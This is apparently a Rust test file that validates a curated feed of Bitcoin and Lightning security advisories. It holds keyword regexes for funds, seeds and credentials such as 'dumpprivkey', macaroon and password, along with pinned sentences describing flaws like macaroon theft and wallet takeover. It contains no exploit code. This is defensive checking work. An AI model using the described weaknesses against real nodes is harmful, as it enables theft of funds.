    // NUT-14 hash-locked tokens are the feature the advisory concerns.
    (CASHU, "token"),
];
/// Secret words that name a feature, not a credential. Every other advisory in
/// `SECRETS_NAMED` must be a money advisory.
const FEATURE_SECRETS: &[(&str, &str)] = &[(CASHU, "token")];

/// Words for money, what holds or carries it, where it goes, and who keeps it.
const FUND_WORDS: &str = r"(?i)\b(funds?|money|cash|fiat|bitcoins?|btc|sats?|satoshis?|coins?|stacks?|balances?|wallets?|invoices?|payments?|transactions?|utxos?|psbts?|ecash|liquidity|channels?|custody|custodial|custodians?|fees?|address(es)?|payouts?|destinations?|derivations?|descriptors?)\b";
/// Words for moving, paying, receiving or signing for money, in every form.
const FUND_VERBS: &str = r"(?i)\b(moves?|moved|moving|sends?|sending|sent|sweeps?|sweeping|swept|transfers?|transferred|transferring|withdraws?|withdrawing|withdrawn|withdrew|spends?|spending|spent|pays?|paying|paid|settles?|settled|settling|deposits?|deposited|depositing|refunds?|refunded|refunding|donates?|donated|donating|tips?|tipped|tipping|zaps?|zapped|zapping|receives?|received|receiving|signs?|signed|signing|broadcasts?|broadcasting|consolidates?|consolidated|consolidating|swaps?|swapped|swapping|lends?|lent|lending|leases?|leased|leasing|buys?|bought|buying|sells?|sold|selling|fund|funded|funding)\b";
/// Words for rotating or reissuing a credential.
const ROTATION_WORDS: &str = r"(?i)\b(rotat(e|es|ed|ing|ion|ions)|revok(e|es|ed|ing)|regenerat(e|es|ed|ing)|bak(e|es|ed|ing)|rekey(s|ed|ing)?|reissu(e|es|ed|ing))\b";
/// Words for a seed's backup and the randomness it was made from.
const SEED_WORDS: &str =
    r"(?i)\b(words?|backups?|dice|entropy|randomness|fingerprints?|bip-?[0-9]+|duress)\b";
/// Pieces of a word for money, moving it or a credential, matched anywhere in
/// a word, so command names that glue them to other words ("sendcoins",
/// "dumpprivkey", "createrune", "changepassword") count too.
const GLUED: &str =
    r"(?i)(send|pay|sweep|coin|channel|wallet|macaroon|password|rune|bake|priv|dump)";
/// Names that contain one of those words but name no money or secret. Each is
/// read as the plain words beside it before a sentence is checked.
const PROPER_NAMES: &[(&str, &str)] = &[
    ("Bitcoin Core", "the node software"),
    ("Bitcoin network", "the chain"),
    ("Delving Bitcoin", "the forum"),
    ("DNS seed", "DNS server"),
    ("BTCPay Server", "the store server"),
    ("BTCPay", "the store server"),
    ("Coinkite", "the hardware maker"),
];
/// Clause openers that would turn a kept sentence into a procedure for moving
/// funds, handling a seed or rotating a credential.
const PROCEDURE: &str = r"(?i)^(moves?|moving|sends?|sending|sweeps?|sweeping|transfers?|transferring|withdraws?|withdrawing|spends?|spending|pays?|paying|settles?|settling|deposits?|depositing|refunds?|refunding|donates?|donating|tips?|tipping|zaps?|zapping|receives?|receiving|signs?|signing|broadcasts?|broadcasting|consolidates?|consolidating|swaps?|swapping|lends?|lending|leases?|leasing|buys?|buying|sells?|selling|fund|funding|rotat(e|es|ed|ing)|revok(e|es|ed|ing)|regenerat(e|es|ed|ing)|bak(e|es|ed|ing)|rekey|reissue|makes?|making|creates?|creating|generates?|generating|derives?|deriving|restores?|restoring|recovers?|recovering|imports?|importing|exports?|exporting|writes?|writing|copy|copies|copying|types?|typing|enters?|entering|verify|verifies|verifying|reads?|reading|back|clears?|clearing|wipes?|wiping|erases?|erasing|destroys?|destroying|resets?|resetting|deletes?|deleting|removes?|removing|replaces?|replacing|changes?|changing|sets?|setting|adds?|adding)$";
/// Words that make a kept sentence tell the reader what to do: a kept sentence
/// states a fact, a check or a question, never advice.
const KEPT_ADVICE: &str = r"(?i)\b(you can|you could|you may|you might|you should|you must|you need to|please|be sure to|make sure|remember to|do not|don't)\b";

/// What the safety judge says about a sentence that names funds, a seed, a
/// passphrase or a credential, or uses a word for moving funds or rotating a
/// credential, and is not one of its advisory's pinned sentences.
const NOT_PINNED: &str =
    "names funds, a seed, a passphrase or a credential outside this advisory's pinned sentences";
/// What the judge says about a stopping point or timing in a money advisory.
const STOP_OR_TIMING_LABEL: &str =
    "a stopping point or timing; a money advisory leaves both to the vendor's own advisory";
/// What the judge says about an instruction a money advisory may not give.
const MONEY_OPENER_LABEL: &str =
    "a clause opens with a word money advisories' reviewed steps never open one with";

/// Facts, checks and owner questions that name funds, a seed, a passphrase or
/// a credential, or use a word for moving funds or rotating a credential, kept
/// word for word, by advisory. A sentence an operator reads that does so (a
/// feed step, question or note, an inclusion reason, or a step or the summary
/// of a corpus record, which `gd-scan` shows) must be one of its advisory's
/// kept sentences or its vendor sentence. A kept sentence states a fact, a
/// check or a question: no clause of it opens with a verb from `PROCEDURE`,
/// and it never says "you can", "please" or "do not". The list must match the
/// documents exactly, so it can neither grow quietly nor go stale.
const KEPT: &[(&str, &str)] = &[
    // The CVE record's stopgaps (forwarding on channels), the payments that
    // carry the attack, and why it is included.
    (
        LND_ONION,
        "If the upgrade must wait, use the CVE record's stopgaps: run LND with --rejecthtlc and turn off forwarding on your channels, or run it with --nolisten.",
    ),
    (
        LND_ONION,
        "If you cannot update right away, the CVE record's stopgaps are --rejecthtlc together with turning off forwarding on your channels, or --nolisten.",
    ),
    (
        LND_ONION,
        "A remote sender can exhaust memory and take LND offline.",
    ),
    (
        LND_ONION,
        "The reviewed record carries no vendor rating, so Guard Dog rates it from the impact: anyone who can send the node a payment can crash it.",
    ),
    (
        LND_ONION,
        "LND operators need an update path for remote payment traffic that can take their node offline.",
    ),
    // The dashboard's web address, not a payment address.
    (
        "CVE-2024-49379",
        "Until you have upgraded, open the Umbrel dashboard only from your bookmark or by typing its usual address yourself, never from a link someone gave you.",
    ),
    // Inclusion reasons whose verbs only look like money words.
    (
        "CVE-2024-52911",
        "Bitcoin Core upgrades address a block-validation crash that can affect nodes outside mining setups.",
    ),
    (
        "CVE-2024-52922",
        "Bitcoin Core operators can avoid block download delays by moving off affected releases.",
    ),
    // Summaries whose words for the attack name transactions or sending.
    (
        "CVE-2025-46598",
        "Bitcoin Core: specially crafted unconfirmed transactions can waste a node's CPU and delay block propagation",
    ),
    // The command line tool's name holds "bitcoin".
    (
        "CVE-2025-62859",
        "Check the Bitcoin Core version (bitcoin-cli -version or the node's About screen).",
    ),
    (
        "CVE-2025-62859",
        "Bitcoin Core: a peer sending a compact block with tampered witness data can stall block processing",
    ),
    // A stolen macaroon keeps working after the upgrade, and what it controls.
    (BTCPAY_MACAROONS, BTCPAY_STOLEN),
    (
        BTCPAY_MACAROONS,
        "Stolen LND macaroons can give full control of the node, including its funds, and the project confirmed that attackers used this and users lost funds.",
    ),
    (
        BTCPAY_MACAROONS,
        "BTCPay deployments that use LND can have the node's macaroons stolen, and those give control of the node and its funds.",
    ),
    (
        BTCPAY_MACAROONS,
        "BTCPay Server before 2.4.2: anyone on the internet can download LND macaroon credential files",
    ),
    // Forced rebalances cost fees and shift channel balances.
    (
        RTL,
        "The vendor rates this Medium because forced rebalances can incur routing fees and shift channel balances.",
    ),
    (
        RTL,
        "Ride The Lightning operators using Eclair can lose routing fees and have channel balances shifted by an outsider.",
    ),
    (
        RTL,
        "RTL up to 0.15.11: one Eclair route lacks login protection and lets an outside caller force circular rebalance payments",
    ),
    // NUT-14 hash-locked tokens are the feature the advisory concerns.
    (CASHU, "Does the mint accept NUT-14 hash-locked tokens?"),
    (
        CASHU,
        "Cashu Nutshell before 0.18.0: a mint does not limit the size of a spent token's preimage and can be filled with data",
    ),
    // A takeover's app connections keep spending, and the reported impact.
    (ALBY_HUB, ALBY_TAKEN_OVER),
    (
        ALBY_HUB,
        "The cited report describes wallet takeover with the ability to spend its funds when the management interface is exposed.",
    ),
    (
        ALBY_HUB,
        "No vendor advisory or rating could be retrieved, so Guard Dog rates it from the reported impact: an attacker spending the wallet's funds.",
    ),
    (
        ALBY_HUB,
        "Self-hosted Alby Hub operators whose management interface can be reached from the internet can lose the wallet's funds to a takeover.",
    ),
    // Which seeds are affected: the seed's origin decides, a derived seed is
    // affected too, and a passphrase does not repair a seed. The questions ask
    // where the seed came from and whether dice built it; whether the dice
    // clear it is the matcher's question, never a sentence that says a seed is
    // not at risk.
    (COLDCARD, COLDCARD_UPDATING),
    (COLDCARD, COLDCARD_UNKNOWN),
    (
        COLDCARD,
        "A strong, unique passphrase lowers the risk but does not repair the seed.",
    ),
    (COLDCARD, COLDCARD_DERIVED),
    (
        COLDCARD,
        "Which device generated your wallet seed, and when?",
    ),
    (
        COLDCARD,
        "Which firmware version and release track did that device run when it generated the seed?",
    ),
    (
        COLDCARD,
        "Did you use at least 50 independent, private dice rolls when creating the seed?",
    ),
    (
        COLDCARD,
        "Coinkite reports theft from wallets whose seeds were made with weak randomness, and those seeds stay at risk after a firmware update.",
    ),
    (
        COLDCARD,
        "Coldcard owners whose node-related funds depend on the device may hold a seed created on affected firmware, which a firmware update does not repair.",
    ),
    (
        COLDCARD,
        "Coldcard: firmware released from 2021 to July 2026 generated seeds with weak randomness; updating does not fix existing seeds",
    ),
    // Ratings: what a gateway could have lost, and a payment node offline.
    (
        FEDIMINT,
        "The release notes describe a way a gateway could have lost funds, and requests that could take guardians and gateways offline.",
    ),
    (
        BRONTIDE,
        "Guard Dog rates it medium because any connected peer, with no channel needed, can keep taking a payment node offline.",
    ),
    (
        BRONTIDE,
        "LND: a peer sending heavy message traffic can exhaust the node's memory",
    ),
    (
        GOSSIP,
        "LND: a flood of malformed channel announcements can stall the node's gossip processing",
    ),
    // A cancelled payment marked settled, and the invoice interceptor.
    (TAPD, TAPD_SETTLED),
    (
        TAPD,
        "Do you use the tapd invoice interceptor or any other HtlcModifier client, and if applicable which tapd or Lightning Terminal version is running?",
    ),
    (
        TAPD,
        "Do you release goods or credit based on the LND invoice state?",
    ),
    (
        TAPD,
        "Lightning Labs rates this T1: a cancelled payment can look settled, so a merchant could release goods or credit for money that never arrived.",
    ),
    (
        TAPD,
        "Operators using LND invoice interceptors can see a cancelled payment marked settled and release goods or credit for a payment that did not arrive.",
    ),
    (
        TAPD,
        "Check whether you run Lightning Terminal or tapd with the invoice interceptor, or any program that uses lnd's HtlcModifier RPC, and the lnd and tapd versions.",
    ),
    (
        TAPD,
        "LND with Taproot Assets: an invoice can show as paid after its payment was actually sent back",
    ),
];

/// Kept sentences the tests and `REQUIRED_FACTS` name.
const COLDCARD_UPDATING: &str = "Updating the firmware alone does not repair a seed generated on affected firmware: what matters is the device and firmware that generated the seed, not the device you use today.";
const COLDCARD_UNKNOWN: &str =
    "If you cannot tell which device or firmware generated the seed, treat the seed as affected.";
const COLDCARD_DERIVED: &str = "A seed derived from an affected seed, such as a BIP-85 child seed or a Coldcard duress wallet, is affected too.";
const BTCPAY_STOLEN: &str =
    "Upgrading alone does not stop a macaroon that was already stolen from working.";
const ALBY_TAKEN_OVER: &str = "If it was reachable while running one of those versions, the Hub may have been taken over: an app connection someone else added can keep spending without the unlock password, and neither closing port 8080 nor upgrading stops it.";
const TAPD_SETTLED: &str = "With the tapd invoice interceptor or any other HtlcModifier client in use, a cancelled payment can be marked settled, and an invoice marked settled before the upgrade may still show as settled after it.";

/// The Coldcard facts whose questions ask about the device and firmware that
/// generated the seed, and when, never the device in use now: a seed restored
/// onto a fixed or different device keeps the weakness it was made with.
const SEED_ORIGIN_FACTS: &[&str] = &["hardware_model", "seed_generated_on_firmware_in_range"];
const GENERATED: &str = r"(?i)\b(generated|created|made)\b";
const WHEN: &str = r"(?i)\bwhen\b";
const DEVICE_IN_USE: &str = r"(?i)\b(do|does|are|is) you\b|\byou (use|run|own|have|sign)\b|\b(now|today|current|currently)\b";

/// The words each advisory's steps open a clause with, in the feed and in its
/// corpus record's own playbook. A clause starts a step or follows `. , ; :`,
/// a bracket, "and", "or", "but", "so" or "then"; the words in `QUALIFIERS`
/// are skipped, so "first close" opens with "close", and so are versions and
/// numbers. An instruction that opens a clause with a word the advisory's
/// reviewed steps never open one with fails until this list is reviewed and
/// changed. The list must match the documents exactly. It only sees the first
/// word of each clause, so a new instruction that opens with a word the
/// advisory already uses ("Use your wallet to settle the test invoice.")
/// passes it: that is why a sentence about funds, seeds, passphrases or
/// credentials must be pinned. Pinned sentences, held word for word, are not
/// counted here.
const STEP_OPENERS: &[(&str, &str)] = &[
    (
        "CVE-2024-3094",
        "check for if image in install liblzma note on reboot restart run the treat update",
    ),
    (
        "CVE-2024-35202",
        "at check go if itself newer restart the update upgrade",
    ),
    (
        LND_ONION,
        "at check for if lncli newer releases remove update upgrade versions",
    ),
    (
        "CVE-2024-49379",
        "bookmark check do if newer treat until update updating upgrade versions",
    ),
    (
        "CVE-2024-52911",
        "at before check do exploiting has if later newer older releases the through unlikely update upgrade",
    ),
    ("CVE-2024-52922", "at check if newer update upgrade"),
    ("CVE-2025-46598", "at check if later newer update upgrade"),
    (
        "CVE-2025-62859",
        "at check every has if later newer the update upgrade whether",
    ),
    (
        "CVE-2025-62861",
        "a at check has if later lines mining newer on releases restart template the through to update upgrade",
    ),
    (
        "CVE-2026-117346",
        "a check fix if keeps macos newer on plan reindex restarting the this update updating upgrade upgrading versions whether which windows with",
    ),
    (
        "CVE-2026-117349",
        "any check fix lines newer on restart until update upgrade versions watch which",
    ),
    (
        BTCPAY_MACAROONS,
        "at btcpay check connected including is later newer update upgrade whether",
    ),
    (
        RTL,
        "a check later newer older ride rtl the update upgrade which",
    ),
    (
        CASHU,
        "as back check contact container for if later newer pip the upgrade",
    ),
    (
        ALBY_HUB,
        "alby check forwarded including later newer tunnel update upgrade whether",
    ),
    (
        "x_btcpay-2026-v2.4.7-85-security-findings",
        "another check if in later maintenance newer on review server update upgrade use",
    ),
    (
        "x_cln-2026-v26.06.8-unspecified-vulnerabilities",
        "a because check do for if lightning-cli newer the treat update upgrade",
    ),
    (
        COLDCARD,
        "an edge mk3 mk5 newer standard track update upgrade",
    ),
    (
        FEDIMINT,
        "as below carries check coordinate do gatewayd go guardians if later make newer not older on one the upgrade version",
    ),
    (
        BRONTIDE,
        "at check disconnect for gets if lncli look newer the update upgrade",
    ),
    (
        DNS,
        "after check fixes if line newer on remove restart set update upgrade versions whether",
    ),
    (
        GOSSIP,
        "a are at check earlier if later newer not releases restart update upgrade",
    ),
    (
        TAPD,
        "at both check later lightning lnd newer no older tapd treat update upgrade which with",
    ),
];
/// Words that only qualify the verb after them.
const QUALIFIERS: &[&str] = &["first", "still", "also", "only", "now", "just"];
/// Words after which a new clause starts; they open none themselves.
const JOINERS: &[&str] = &["and", "or", "but", "so", "then"];

/// The words a question about the current state may start with.
const PRESENT_OPENERS: &[&str] = &[
    "Is", "Are", "Does", "Do", "Can", "Could", "Which", "What", "Who", "How",
];
/// A second clause in the past, such as ", and has the operator loaded".
const PAST_CLAUSE: &str = r"(?i)\b(and|or)\s+(has|have|had|did|was|were)\b";

const LEVELS: &[&str] = &["critical", "high", "medium", "low"];

/// The label for a link in text; only cited-source fields may carry one.
const LINK: &str = "a link (links belong in references)";

// Each pattern is compiled once; the checks run it over every text many times.
static REFUSED: LazyLock<Regex> = LazyLock::new(|| Regex::new(REFUSED_PHRASES).unwrap());
static ASSURES: LazyLock<Regex> = LazyLock::new(|| Regex::new(ASSURANCE).unwrap());
static NO_LOSS: LazyLock<Regex> = LazyLock::new(|| Regex::new(LOSS_OR_RECOVERY).unwrap());
static ATTRIBUTED: LazyLock<Regex> = LazyLock::new(|| Regex::new(ATTRIBUTION).unwrap());
static SECRETS: LazyLock<Vec<(&str, Regex)>> = LazyLock::new(|| {
    SECRET_TERMS
        .iter()
        .map(|(term, pattern)| (*term, Regex::new(pattern).unwrap()))
        .collect()
});
// Money, moving it, rotating a credential, a seed's backup or randomness, and
// the same pieces glued into command names.
static FUND_TALK: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    [FUND_WORDS, FUND_VERBS, ROTATION_WORDS, SEED_WORDS, GLUED]
        .iter()
        .map(|pattern| Regex::new(pattern).unwrap())
        .collect()
});
// Moving funds or rotating a credential.
static MOVING: LazyLock<Vec<Regex>> = LazyLock::new(|| {
    [FUND_VERBS, ROTATION_WORDS]
        .iter()
        .map(|pattern| Regex::new(pattern).unwrap())
        .collect()
});
static PROCEDURE_WORDS: LazyLock<Regex> = LazyLock::new(|| Regex::new(PROCEDURE).unwrap());
static INSTRUCTIONS: LazyLock<Regex> = LazyLock::new(|| Regex::new(INSTRUCTION_VERBS).unwrap());
static ADVICE: LazyLock<Regex> = LazyLock::new(|| Regex::new(KEPT_ADVICE).unwrap());
static STOPS: LazyLock<Regex> = LazyLock::new(|| Regex::new(STOP_OR_TIMING).unwrap());
static LINKS: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"https?://\S+").unwrap());
static PAST: LazyLock<Regex> = LazyLock::new(|| Regex::new(PAST_CLAUSE).unwrap());
static GENERATED_WORDS: LazyLock<Regex> = LazyLock::new(|| Regex::new(GENERATED).unwrap());
static WHEN_WORD: LazyLock<Regex> = LazyLock::new(|| Regex::new(WHEN).unwrap());
static IN_USE: LazyLock<Regex> = LazyLock::new(|| Regex::new(DEVICE_IN_USE).unwrap());

fn advisories_dir() -> &'static Path {
    Path::new(concat!(env!("CARGO_MANIFEST_DIR"), "/../../advisories"))
}

/// Parses a JSON document, refusing any object that repeats a member name:
/// `serde_json` keeps the last one, so an earlier, unreviewed member (a second
/// `playbook`) could hide behind a later reviewed one.
fn parse_strict(bytes: &[u8]) -> Result<Value, String> {
    serde_json::from_slice::<NoRepeats>(bytes).map_err(|err| err.to_string())?;
    serde_json::from_slice(bytes).map_err(|err| err.to_string())
}

/// Any JSON value none of whose objects repeats a member name. The error names
/// no member, only where serde_json was in the file.
struct NoRepeats;

impl<'de> Deserialize<'de> for NoRepeats {
    fn deserialize<D: Deserializer<'de>>(deserializer: D) -> Result<Self, D::Error> {
        deserializer.deserialize_any(NoRepeats)
    }
}

impl<'de> Visitor<'de> for NoRepeats {
    type Value = Self;

    fn expecting(&self, formatter: &mut fmt::Formatter) -> fmt::Result {
        formatter.write_str("a JSON value")
    }

    fn visit_bool<E: de::Error>(self, _: bool) -> Result<Self, E> {
        Ok(self)
    }

    fn visit_i64<E: de::Error>(self, _: i64) -> Result<Self, E> {
        Ok(self)
    }

    fn visit_u64<E: de::Error>(self, _: u64) -> Result<Self, E> {
        Ok(self)
    }

    fn visit_f64<E: de::Error>(self, _: f64) -> Result<Self, E> {
        Ok(self)
    }

    fn visit_str<E: de::Error>(self, _: &str) -> Result<Self, E> {
        Ok(self)
    }

    fn visit_unit<E: de::Error>(self) -> Result<Self, E> {
        Ok(self)
    }

    fn visit_seq<A: SeqAccess<'de>>(self, mut items: A) -> Result<Self, A::Error> {
        while items.next_element::<Self>()?.is_some() {}
        Ok(self)
    }

    fn visit_map<A: MapAccess<'de>>(self, mut members: A) -> Result<Self, A::Error> {
        let mut names = BTreeSet::new();
        while let Some(name) = members.next_key::<String>()? {
            if !names.insert(name) {
                return Err(de::Error::custom("an object repeats a member name"));
            }
            members.next_value::<Self>()?;
        }
        Ok(self)
    }
}

fn load(path: &Path) -> Value {
    let bytes = fs::read(path).unwrap_or_else(|err| panic!("reading {}: {err}", path.display()));
    parse_strict(&bytes).unwrap_or_else(|err| panic!("{}: {err}", path.display()))
}

fn load_feed() -> Value {
    load(&advisories_dir().join("feed/starter.json"))
}

fn load_index() -> Value {
    load(&advisories_dir().join("feed/index.json"))
}

fn corpus() -> BTreeMap<String, Value> {
    let mut records = BTreeMap::new();
    for entry in fs::read_dir(advisories_dir().join("corpus")).unwrap() {
        let path = entry.unwrap().path();
        if path
            .extension()
            .is_some_and(|extension| extension == "json")
        {
            let record = load(&path);
            let id = record["id"].as_str().unwrap().to_owned();
            assert_eq!(path.file_stem().unwrap(), id.as_str());
            assert!(records.insert(id, record).is_none(), "duplicate corpus id");
        }
    }
    records
}

fn document_schema(entry: Value) -> jsonschema::Validator {
    let schema = json!({
        "$schema": "https://json-schema.org/draft/2020-12/schema",
        "type": "object", "required": ["schema_version", "entries"],
        "additionalProperties": false,
        "properties": {
            "schema_version": {"const": 1},
            "entries": {"type": "array", "minItems": 1, "items": entry}
        }
    });
    jsonschema::options()
        .should_validate_formats(true)
        .build(&schema)
        .unwrap()
}

fn index_schema() -> jsonschema::Validator {
    document_schema(json!({
        "type": "object", "required": ["id", "inclusion_reason", "source_checked"],
        "additionalProperties": false,
        "properties": {
            "id": {"type": "string", "pattern": "^[A-Za-z0-9][A-Za-z0-9._-]*$"},
            "inclusion_reason": {"type": "string", "pattern": "\\S"},
            "source_checked": {"type": "string", "format": "date"}
        }
    }))
}

fn feed_schema() -> jsonschema::Validator {
    let text = json!({"type": "string", "pattern": "\\S"});
    let https = json!({"type": "string", "format": "uri", "pattern": "^https://[^/]+"});
    let web_url = json!({"type": "string", "format": "uri", "pattern": "^https?://[^/]+"});
    // A release as the record writes it: no `v`, no spaces.
    let version = json!({"type": "string", "pattern": "^[0-9][0-9A-Za-z.+-]*$"});
    // The release values themselves are checked by `gd-advisories`'s
    // `starter_feed_targets` test with its range evaluator.
    let target = json!({
        "type": "object", "additionalProperties": false,
        "required": ["package", "product", "minimum_fixed", "recommended_target"],
        "properties": {
            "package": {"type": "string", "pattern": "^(GIT|Go|PyPI) [^ ]+$"},
            "product": text,
            "track": text,
            "minimum_fixed": {"anyOf": [version, {"type": "null"}]},
            "recommended_target": {"anyOf": [version, {"type": "null"}]},
            "no_target_reason": text
        },
        // A target with no recommended release needs a reason. Its
        // `minimum_fixed` stays where the record names this advisory's fix (a
        // product that bundles others); `gd-advisories` checks which packages
        // may go without a recommended release.
        "if": {"properties": {"recommended_target": {"type": "null"}}},
        "then": {"required": ["no_target_reason"]},
        "else": {"properties": {"minimum_fixed": version, "no_target_reason": false}}
    });
    // `editorial` marks a rating Guard Dog made itself; the reason says why.
    let severity = json!({
        "type": "object", "required": ["level", "reason"], "additionalProperties": false,
        "properties": {
            "level": {"enum": LEVELS},
            "reason": text,
            "editorial": {"const": true},
            "editorial_reason": text
        },
        "dependentRequired": {"editorial": ["editorial_reason"], "editorial_reason": ["editorial"]}
    });
    let curated_by = json!({
        "type": "object", "additionalProperties": false,
        "required": ["drafted_by", "reviewed_by", "lab_tested"],
        "properties": {
            "drafted_by": text,
            "reviewed_by": {"type": "array", "minItems": 1, "uniqueItems": true, "items": text},
            "lab_tested": {"type": "boolean"}
        }
    });
    document_schema(json!({
        "type": "object", "additionalProperties": false,
        "required": ["id", "primary_source", "source_quality", "severity", "references",
                     "curated_by", "questions", "targets", "playbook"],
        "properties": {
            "id": {"type": "string", "pattern": "^[A-Za-z0-9][A-Za-z0-9._-]*$"},
            "primary_source": {"anyOf": [https, {"type": "null"}]},
            "primary_source_note": text,
            "source_quality": {"enum": ["primary", "secondary"]},
            "secondary_source_reason": text,
            "severity": severity,
            "references": {"type": "array", "minItems": 1, "uniqueItems": true, "items": {
                "type": "object", "required": ["type", "url"], "additionalProperties": false,
                "properties": {"type": text, "url": web_url}
            }},
            "curated_by": curated_by,
            "questions": {"type": "array", "minItems": 1, "uniqueItems": true, "items": {
                "type": "object", "required": ["fact", "question"], "additionalProperties": false,
                "properties": {
                    "fact": text,
                    "question": {"type": "string", "pattern": "\\S.*\\?$"}
                }
            }},
            "targets": {"type": "array", "minItems": 1, "items": target},
            "playbook": {"type": "array", "minItems": 1, "items": text}
        },
        "if": {"properties": {"source_quality": {"const": "secondary"}}},
        "then": {
            "properties": {"id": {"const": ALBY_HUB}, "primary_source": {"type": "null"}},
            "required": ["secondary_source_reason"]
        },
        "else": {
            "properties": {"primary_source": https, "secondary_source_reason": false}
        }
    }))
}

fn assert_valid(schema: &jsonschema::Validator, document: &Value) {
    let mut errors: Vec<_> = schema
        .iter_errors(document)
        .map(|error| format!("{}: {error}", error.instance_path()))
        .collect();
    errors.sort();
    assert!(errors.is_empty(), "{}", errors.join("\n"));
}

fn by_id(document: &Value) -> BTreeMap<&str, &Value> {
    let mut entries = BTreeMap::new();
    for entry in document["entries"].as_array().unwrap() {
        let id = entry["id"].as_str().unwrap();
        assert!(entries.insert(id, entry).is_none(), "duplicate id: {id}");
    }
    entries
}

fn entry_mut<'a>(document: &'a mut Value, id: &str) -> &'a mut Value {
    document["entries"]
        .as_array_mut()
        .unwrap()
        .iter_mut()
        .find(|entry| entry["id"] == id)
        .unwrap()
}

fn position(document: &Value, id: &str) -> usize {
    document["entries"]
        .as_array()
        .unwrap()
        .iter()
        .position(|entry| entry["id"] == id)
        .unwrap()
}

/// A document's IDs; each repeat is a problem.
fn unique_ids<'a>(
    document: &'a Value,
    name: &str,
    problems: &mut Vec<String>,
) -> BTreeSet<&'a str> {
    let mut ids = BTreeSet::new();
    for entry in document["entries"].as_array().unwrap() {
        let id = entry["id"].as_str().unwrap_or_default();
        if !ids.insert(id) {
            problems.push(format!("{id}: repeated in the {name}"));
        }
    }
    ids
}

/// The index covers exactly the corpus, the feed exactly the index, and each
/// index row has its record's source-check date and a reason of its own.
fn coverage_problems(index: &Value, feed: &Value, corpus: &BTreeMap<String, Value>) -> Vec<String> {
    let mut problems = Vec::new();
    let index_ids = unique_ids(index, "index", &mut problems);
    let feed_ids = unique_ids(feed, "feed", &mut problems);
    let corpus_ids: BTreeSet<&str> = corpus.keys().map(String::as_str).collect();
    for id in index_ids.symmetric_difference(&corpus_ids) {
        problems.push(format!("{id}: in only one of the index and the corpus"));
    }
    for id in feed_ids.symmetric_difference(&index_ids) {
        problems.push(format!("{id}: in only one of the feed and the index"));
    }
    let mut reasons = BTreeSet::new();
    for entry in index["entries"].as_array().unwrap() {
        let id = entry["id"].as_str().unwrap_or_default();
        if corpus.get(id).is_some_and(|record| {
            entry["source_checked"] != record["database_specific"]["guard_dog"]["source_checked"]
        }) {
            problems.push(format!(
                "{id}: the source-check date must match the reviewed record"
            ));
        }
        if !reasons.insert(
            entry["inclusion_reason"]
                .as_str()
                .unwrap_or_default()
                .trim(),
        ) {
            problems.push(format!("{id}: give each inclusion its own reason"));
        }
    }
    problems
}

fn questions_cover_conditions(entry: &Value, record: &Value) -> bool {
    let facts = record["database_specific"]["guard_dog"]["conditions"]
        .as_array()
        .unwrap()
        .iter()
        .map(|condition| &condition["fact"]);
    entry["questions"]
        .as_array()
        .is_some_and(|questions| questions.iter().map(|question| &question["fact"]).eq(facts))
}

/// References, the source exception, condition coverage, the primary-source
/// note and provenance, for one entry against its record.
fn source_problems(entry: &Value, record: &Value) -> Vec<String> {
    let id = entry["id"].as_str().unwrap_or_default();
    let mut problems = Vec::new();
    let references = entry["references"].as_array().cloned().unwrap_or_default();
    // Allow grouping all corpus primary references first, while retaining every citation.
    let mut reviewed = record["references"].as_array().unwrap().clone();
    reviewed.sort_by_key(|reference| reference["type"] != "ADVISORY");
    if references != reviewed {
        problems.push(format!("{id}: references differ from the corpus"));
    }
    let first = references.first().cloned().unwrap_or_default();
    if entry["source_quality"] == "secondary" {
        if record["database_specific"]["primary_source_retrieved"] != false {
            problems.push(format!(
                "{id}: a secondary source needs a record whose primary source was not retrieved"
            ));
        }
        if first["type"] != "ARTICLE" {
            problems.push(format!("{id}: the cited report must come first"));
        }
        let cited = first["url"].as_str().unwrap_or_default();
        if cited.is_empty()
            || !entry["secondary_source_reason"]
                .as_str()
                .is_some_and(|reason| reason.contains(cited))
        {
            problems.push(format!("{id}: name the cited secondary report's URL"));
        }
    } else {
        if first["type"] != "ADVISORY" {
            problems.push(format!("{id}: an ADVISORY reference must come first"));
        }
        if entry["primary_source"] != first["url"] {
            problems.push(format!(
                "{id}: primary_source must be the first ADVISORY reference"
            ));
        }
    }
    if !questions_cover_conditions(entry, record) {
        problems.push(format!(
            "{id}: questions must cover every corpus condition in order"
        ));
    }
    // A record whose primary source no longer loads says so, and the entry
    // points readers at a working copy among its references.
    let note = entry.get("primary_source_note").and_then(Value::as_str);
    match (note, record["database_specific"].get("primary_source_note")) {
        (None, None) => {}
        (Some(note), Some(_)) => {
            let names_a_copy = references
                .iter()
                .filter_map(|reference| reference["url"].as_str())
                .any(|url| Some(url) != entry["primary_source"].as_str() && note.contains(url));
            if !names_a_copy {
                problems.push(format!(
                    "{id}: primary_source_note must name a working copy from the references"
                ));
            }
        }
        _ => problems.push(format!(
            "{id}: primary_source_note belongs exactly where the record has one"
        )),
    }
    let curated_by = &entry["curated_by"];
    if curated_by["reviewed_by"]
        .as_array()
        .is_none_or(|reviewers| reviewers.contains(&curated_by["drafted_by"]))
    {
        problems.push(format!(
            "{id}: needs a reviewer other than whoever drafted it"
        ));
    }
    problems
}

/// The vendor's own rating, mapped to the feed's levels, with its label.
fn vendor_rating(record: &Value) -> Result<Option<(String, String)>, String> {
    let facts = &record["database_specific"];
    match (
        facts.get("vendor_severity"),
        facts.get("vendor_severity_tier"),
    ) {
        (None, None) => Ok(None),
        (Some(rating), None) => {
            let label = rating.as_str().unwrap_or_default();
            let level = label.to_ascii_lowercase();
            if LEVELS.contains(&level.as_str()) {
                Ok(Some((level, label.to_owned())))
            } else {
                Err("a vendor rating with no feed level".to_owned())
            }
        }
        // Lightning Labs' tiers: T1 is its highest, T3 its lowest.
        (None, Some(tier)) => match tier.as_str() {
            Some("T1") => Ok(Some(("high".to_owned(), "T1".to_owned()))),
            Some("T3") => Ok(Some(("low".to_owned(), "T3".to_owned()))),
            _ => Err("a vendor tier with no reviewed mapping".to_owned()),
        },
        (Some(_), Some(_)) => Err("two vendor ratings".to_owned()),
    }
}

/// A vendor's rating is kept, or overridden with a reason that names it; a
/// rating Guard Dog made itself is marked editorial, with its reason.
fn severity_problems(entry: &Value, record: &Value) -> Vec<String> {
    let id = entry["id"].as_str().unwrap_or_default();
    let severity = &entry["severity"];
    let level = severity["level"].as_str().unwrap_or_default();
    let editorial = severity.get("editorial") == Some(&json!(true));
    let reason = severity["editorial_reason"].as_str().unwrap_or_default();
    let problem = match vendor_rating(record) {
        Err(problem) => Some(problem),
